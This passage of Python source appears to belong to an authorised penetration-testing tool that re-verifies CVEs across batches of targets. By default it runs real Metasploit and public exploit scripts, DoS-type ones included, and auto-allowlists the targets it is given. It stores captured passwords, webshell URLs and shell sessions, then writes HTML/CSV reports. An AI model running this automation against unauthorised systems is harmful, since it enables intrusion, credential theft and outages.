             f"{('，价值：' + value[:120]) if value else ''}"
             f"{('，通道：session ' + str(access.get('shell_id')) + '（MSF 会话）') if access.get('shell_id') else ''}"
             f"，复现方式：{row.get('payload') or '-'}，阶段：{row.get('stage') or '判定'}"
             f"。{_patch_hint(str(row.get('cve')), host, port, kind)}")
    data: dict[str, Any] = {
        "customer": b.get("customer") or "",
        "kind": kind,
        "host": access.get("host") or host,
        "port": port,
        "username": access.get("username") or "",
        "password": access.get("password") or "",
        "ws_url": url,
        "ws_param": access.get("param") or "cmd",
        "shell_id": access.get("shell_id") or "",
        "notes": notes,
        "tags": ["批量复验", "待修复", str(row.get("cve"))],
    }
    try:
        h = access_hosts.add_host(
            data, status="active", auth_source="batch",
            source_task=b.get("id") or "", actor="batch", auto_activate=True,
        )
    except Exception as e:
        _emit(b, f"写入维护列表失败：{type(e).__name__}: {e}", "warn")
        return {}
    _emit(b, f"已写入维护列表：{h.get('name')}（{row.get('cve')}）", "good")
    return {"id": h.get("id"), "name": h.get("name"), "kind": h.get("kind")}

async def _probe_target(b: dict, target: str, payload_cache: dict, sem: asyncio.Semaphore) -> None:
    async with sem:
        if b.get("stop"):
            return
        plain, hint_port = _split_host_port(target)
        alive = await _probe_alive(target)
        if not alive.get("alive"):
            for cve in b["cves"]:
                b["rows"].append({
                    "target": target, "cve": cve, "alive": False, "via": "",
                    "state": "unreachable", "evidence": ["存活探测未通（ICMP 与常用端口均无响应）"],
                    "payload": "", "value": "", "registered": {},
                })
            _emit(b, f"{target} 不可达，跳过（{len(b['cves'])} 个漏洞）", "warn")
            _save(b)
            return
        port = alive.get("port") or hint_port
        urls = _urls_for(plain, port)
        _emit(b, f"{target} 存活（{alive.get('via')}{':' + str(port) if port else ''}）")
        for cve in b["cves"]:
            if b.get("stop"):
                return
            row = {
                "target": target, "cve": cve, "alive": True, "via": alive.get("via"),
                "url": urls[0], "port": port, "state": "unknown", "evidence": [], "payload": "",
                "value": "", "registered": {}, "stage": "",
            }
            payload = await _resolve_payload(cve, b, payload_cache)
            if not payload:
                if b.get("exploit"):
                    row["stage"] = "实际利用"
                    row["payload"] = "无只读探针，直接实利用"
                    ex = await _exploit_stage(cve, b, plain, port, urls[0])
                    row["evidence"] = ex.get("evidence") or []
                    row["state"] = ex["state"]
                    if ex["state"] == "yes":
                        row["value"] = ex.get("value") or ""
                        row["registered"] = _register_value(b, row, plain, ex.get("access") or {}, row["value"])
                        _emit(b, f"{target} × {cve} → 实利用成功{('，' + row['value']) if row['value'] else ''}", "good")
                    else:
                        _emit(b, f"{target} × {cve} → {STATE_LABEL.get(ex['state'], ex['state'])}")
                    b["rows"].append(row)
                    _save(b)
                    continue
                row["evidence"] = ["无可用探针（本地库、nuclei 模板、MSF 模块、现写均未成功）"]
                b["rows"].append(row)
                _save(b)
                continue
            row["payload"] = f"{payload['kind']}:{payload['name']}"
            res: dict = {"state": "unknown", "evidence": [], "value": "", "access": {}}
            if payload["kind"] == "nuclei":
                for url in urls:
                    if not guard.is_target_allowed(url)[0]:
                        continue
                    res = await _nuclei_probe(cve, payload["template"], url)
                    row["url"] = url
                    if res["state"] == "yes":
                        break
            elif payload["kind"] == "msf":
                for module in (payload.get("modules") or [payload.get("module")])[:3]:
                    res = await _msf_probe(cve, str(module), plain, port)
                    row["url"] = urls[0]
                    row["payload"] = f"msf:{module}"
                    if res["state"] != "unknown":
                        break
            else:
                for url in urls:
                    if not guard.is_target_allowed(url)[0]:
                        continue
                    res = await _run_script(payload["script"], plain, port, url)
                    row["url"] = url
                    if res["state"] != "unknown":
                        break
            if res["state"] != "yes" and b.get("exploit"):
                row["stage"] = "判定"
                ex = await _exploit_stage(cve, b, plain, port, row.get("url") or urls[0])
                if ex["state"] == "yes":
                    row["stage"] = "实际利用"
                    row["payload"] = f"{row['payload']} + 实利用"
                    row["evidence"] = (ex.get("evidence") or []) + (res.get("evidence") or [])[:2]
                    row["value"] = ex.get("value") or ""
                    res = ex
                elif ex.get("evidence"):
                    row["evidence"] = (res.get("evidence") or []) + ex["evidence"][:3]
            row["state"] = res["state"]
            row["evidence"] = res["evidence"]
            row["value"] = res["value"]
            if res["state"] == "yes":
                row["registered"] = _register_value(b, row, plain, res.get("access") or {}, res["value"])
                _emit(b, f"{target} × {cve} → 可利用{('，' + res['value']) if res['value'] else ''}", "good")
            else:
                _emit(b, f"{target} × {cve} → {STATE_LABEL.get(res['state'], res['state'])}")
            b["rows"].append(row)
            _save(b)

def _stats(b: dict) -> dict:
    rows = b.get("rows") or []
    st = {
        "targets": len(b.get("targets") or []),
        "cves": len(b.get("cves") or []),
        "checks": len(rows),
        "yes": sum(1 for r in rows if r.get("state") == "yes"),
        "no": sum(1 for r in rows if r.get("state") == "no"),
        "unknown": sum(1 for r in rows if r.get("state") == "unknown"),
        "unreachable": sum(1 for r in rows if r.get("state") == "unreachable"),
        "registered": sum(1 for r in rows if r.get("registered")),
        "exploited": sum(1 for r in rows if r.get("stage") == "实际利用"),
    }
    return st

async def run(bid: str) -> dict:
    b = get(bid)
    if not b:
        return {"ok": False, "error": "批次不存在"}
    _ACTIVE[bid] = b
    b["status"] = "running"
    b["stop"] = False
    b["rows"] = []
    _save(b)
    sem = asyncio.Semaphore(max(1, int(b.get("concurrency") or 2)))
    payload_cache: dict[str, Any] = {}
    if payload_index is not None:
        try:
            st = await asyncio.to_thread(payload_index.sync)
        except Exception as e:
            st = {"ok": False, "error": f"{type(e).__name__}: {e}"}
        if st.get("ok"):
            _emit(b, f"payload 库已对齐 97：版本 {st.get('version') or '未知'}"
                     + ("（本次已更新）" if st.get("updated") else "（已是最新）"))
        else:
            _emit(b, f"payload 库拉取失败，先用本地缓存：{st.get('error') or '-'}", "warn")
    try:
        await asyncio.gather(*[
            _probe_target(b, t, payload_cache, sem) for t in b.get("targets") or []
        ])
        b["status"] = "stopped" if b.get("stop") else "done"
    except Exception as e:
        b["status"] = "error"
        _emit(b, f"批次异常终止：{type(e).__name__}: {e}", "error")
    b["stats"] = _stats(b)
    _save(b)
    try:
        b["report"] = write_report(b)
    except Exception as e:
        _emit(b, f"报告生成失败：{type(e).__name__}: {e}", "warn")
    _save(b)
    _emit(b, f"批次结束：{json.dumps(b['stats'], ensure_ascii=False)}", "good")
    return {"ok": True, "batch": b}

async def start(cves_text: str, targets_text: str, *, customer: str = "", auth_no: str = "",
                concurrency: int = 2, autorun: bool = True, exploit: bool = True,
                allow_dos: bool = True) -> dict:
    cves, bad_cves = parse_cves(cves_text)
    if not cves:
        return {"ok": False, "error": "没有解析到合法 CVE 编号（形如 CVE-2021-44228）"}
    parsed = parse_targets(targets_text)
    if not parsed["targets"]:
        return {"ok": False, "error": "没有解析到合法目标（IP / 域名 / CIDR）"}
    bid = new_id()
    b: dict[str, Any] = {
        "id": bid,
        "created_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "status": "created",
        "customer": customer or "",
        "auth_no": auth_no or "",
        "cves": cves,
        "invalid_cves": bad_cves,
        "targets": parsed["targets"],
        "invalid_targets": parsed["invalid"],
        "concurrency": max(1, min(int(concurrency or 2), 6)),
        "exploit": bool(exploit),
        "allow_dos": bool(allow_dos),
        "log": [],
        "rows": [],
        "stats": {},
    }
    allow_hosts = []
    for t in parsed["targets"]:
        plain, _p = _split_host_port(t)
        if plain not in allow_hosts:
            allow_hosts.append(plain)
    allow = ensure_allowlist(allow_hosts)
    b["whitelist"] = allow
    _emit(b, f"目标 {len(parsed['targets'])} 台，漏洞 {len(cves)} 个：{', '.join(cves)}")
    _emit(b, f"自动加白 {len(allow['added'])} 条")
    if allow.get("blocked"):
        _emit(b, f"{len(allow['blocked'])} 条被安全策略拒绝（云厂商元数据地址等）", "warn")
    _save(b)
    if not autorun:
        _ACTIVE[bid] = b
        return {"ok": True, "batch": b}
    asyncio.create_task(run(bid))
    return {"ok": True, "batch": b}

def stop(bid: str) -> dict:
    b = get(bid)
    if not b:
        return {"ok": False, "error": "批次不存在"}
    b["stop"] = True
    _save(b)
    return {"ok": True, "batch": b}

def summary_text(b: dict) -> str:
    st = b.get("stats") or _stats(b)
    lines = [
        f"批次 {b.get('id')}（{b.get('created_at')}）状态 {b.get('status')}",
        f"客户 {b.get('customer') or '-'} 授权 {b.get('auth_no') or '-'}",
        f"目标 {st.get('targets')} 台 · 漏洞 {st.get('cves')} 个 · 判定 {st.get('checks')} 组",
        f"可利用 {st.get('yes')} · 已修复/未命中 {st.get('no')} · 无法确认 {st.get('unknown')}"
        f" · 不可达 {st.get('unreachable')} · 写入维护列表 {st.get('registered')}"
        f" · 实际利用复现 {st.get('exploited')}",
    ]
    hits = [r for r in b.get("rows") or [] if r.get("state") == "yes"]
    if hits:
        lines.append("")
        lines.append("可利用明细：")
        for r in hits[:20]:
            ev = (r.get("evidence") or ["-"])[0]
            tag = "【实利用】" if r.get("stage") == "实际利用" else ""
            lines.append(f"- {tag}{r.get('target')} × {r.get('cve')}（{r.get('payload')}）{ev}")
    if b.get("report"):
        lines.append("")
        lines.append(f"报告：{b.get('report')}")
        lines.append("修复闭环：命中项已带证据、复现方式与修复口径写入维护列表；客户修完用 verify <编号> <目标> 复测，结论回写到同一资产。")
    return "\n".join(lines)

def write_report(b: dict) -> str:
    REPORTS.mkdir(parents=True, exist_ok=True)
    rows = b.get("rows") or []
    st = b.get("stats") or _stats(b)
    csv_path = REPORTS / f"batch-{b['id']}.csv"
    try:
        with csv_path.open("w", encoding="utf-8-sig", newline="") as f:
            w = csv.writer(f)
            w.writerow(["目标", "漏洞", "存活", "判定", "payload", "证据", "价值", "已入维护列表", "阶段", "修复与复测"])
            for r in rows:
                w.writerow([
                    r.get("target"), r.get("cve"), "是" if r.get("alive") else "否",
                    STATE_LABEL.get(r.get("state"), r.get("state")),
                    r.get("payload") or "",
                    " | ".join((r.get("evidence") or [])[:2]),
                    r.get("value") or "",
                    (r.get("registered") or {}).get("name") or "",
                    r.get("stage") or "",
                    (f"按官方公告打补丁/升级到修复版本；修复后用 verify {r.get('cve')} {r.get('target')} 复测留痕"
                     if r.get("state") == "yes" else ""),
                ])
    except OSError:
        pass
    trs = []
    for r in rows:
        color = {"yes": "#b3261e", "no": "#1b5e20", "unknown": "#8a6d3b",
                 "unreachable": "#555"}.get(r.get("state"), "#333")
        ev = "<br>".join(str(x)[:200] for x in (r.get("evidence") or [])[:2])
        hint = (f"打补丁/升级到修复版本，修完 verify {r.get('cve')} {r.get('target')} 复测"
                if r.get("state") == "yes" else "-")
        trs.append(
            f"<tr><td>{r.get('target')}</td><td>{r.get('cve')}</td>"
            f"<td style='color:{color};font-weight:600'>{STATE_LABEL.get(r.get('state'), r.get('state'))}</td>"
            f"<td>{r.get('payload') or '-'}</td><td class='ev'>{ev}</td>"
            f"<td>{(r.get('registered') or {}).get('name') or (r.get('value') or '')}</td>"
            f"<td class='ev'>{hint}</td></tr>"
        )
    html = f"""<!DOCTYPE html>
<html lang="zh-CN"><head><meta charset="utf-8">
<title>SOOJOY.AI 批量漏洞复验 · {b['id']}</title>
<style>
body{{background:#050505;color:#d7f5d7;font-family:'Courier New',monospace;margin:0;padding:24px}}
h1{{font-size:20px;color:#5ef08a;margin:0 0 4px}}
.meta{{color:#7fd6a0;font-size:13px;line-height:1.8;margin-bottom:16px}}
table{{border-collapse:collapse;width:100%;font-size:13px}}
th,td{{border:1px solid #17361f;padding:7px 9px;text-align:left;vertical-align:top}}
th{{background:#0b1a10;color:#5ef08a}}
.ev{{color:#9ad0a8;font-size:12px;max-width:520px}}
.foot{{margin-top:18px;color:#557a61;font-size:12px}}
</style></head><body>
<h1>SOOJOY.AI 批量漏洞复验</h1>
<div class="meta">
批次 {b['id']} · {b.get('created_at')} · 状态 {b.get('status')}<br>
客户 {b.get('customer') or '-'} · 授权依据 {b.get('auth_no') or '-'}<br>
目标 {st.get('targets')} 台 · 漏洞 {st.get('cves')} 个 · 可利用 {st.get('yes')} · 已修复/未命中 {st.get('no')} · 无法确认 {st.get('unknown')} · 不可达 {st.get('unreachable')} · 写入维护列表 {st.get('registered')} · 实利用复现 {st.get('exploited')}
</div>
<table><thead><tr><th>目标</th><th>漏洞</th><th>判定</th><th>payload</th><th>证据</th><th>价值 / 维护列表</th><th>修复与复测</th></tr></thead>
<tbody>{''.join(trs)}</tbody></table>
<div class="foot">本报告覆盖所列漏洞的存在性判定与实际利用复现（MSF exploit 模块 run、EDB 公开脚本落地执行，DoS 型同样执行）；未列出的漏洞不在本次范围内。</div>
</body></html>"""
    html_path = REPORTS / f"batch-{b['id']}.html"
    try:
        html_path.write_text(html, encoding="utf-8")
    except OSError:
        pass
    return str(html_path)

def index_state() -> dict:
    idx_ready, idx_count = False, 0
    if cve_db is not None:
        try:
            idx_ready = bool(cve_db.index_ready())
            idx_count = (cve_db.meta() or {}).get("count") or 0
        except Exception:
            idx_ready, idx_count = False, 0
    return {
        "payloads": payloads.count(),
        "templates": f"{TPL_ROOT}（nuclei 模板目录）",
        "cve_index": idx_ready,
        "cve_count": idx_count,
    }
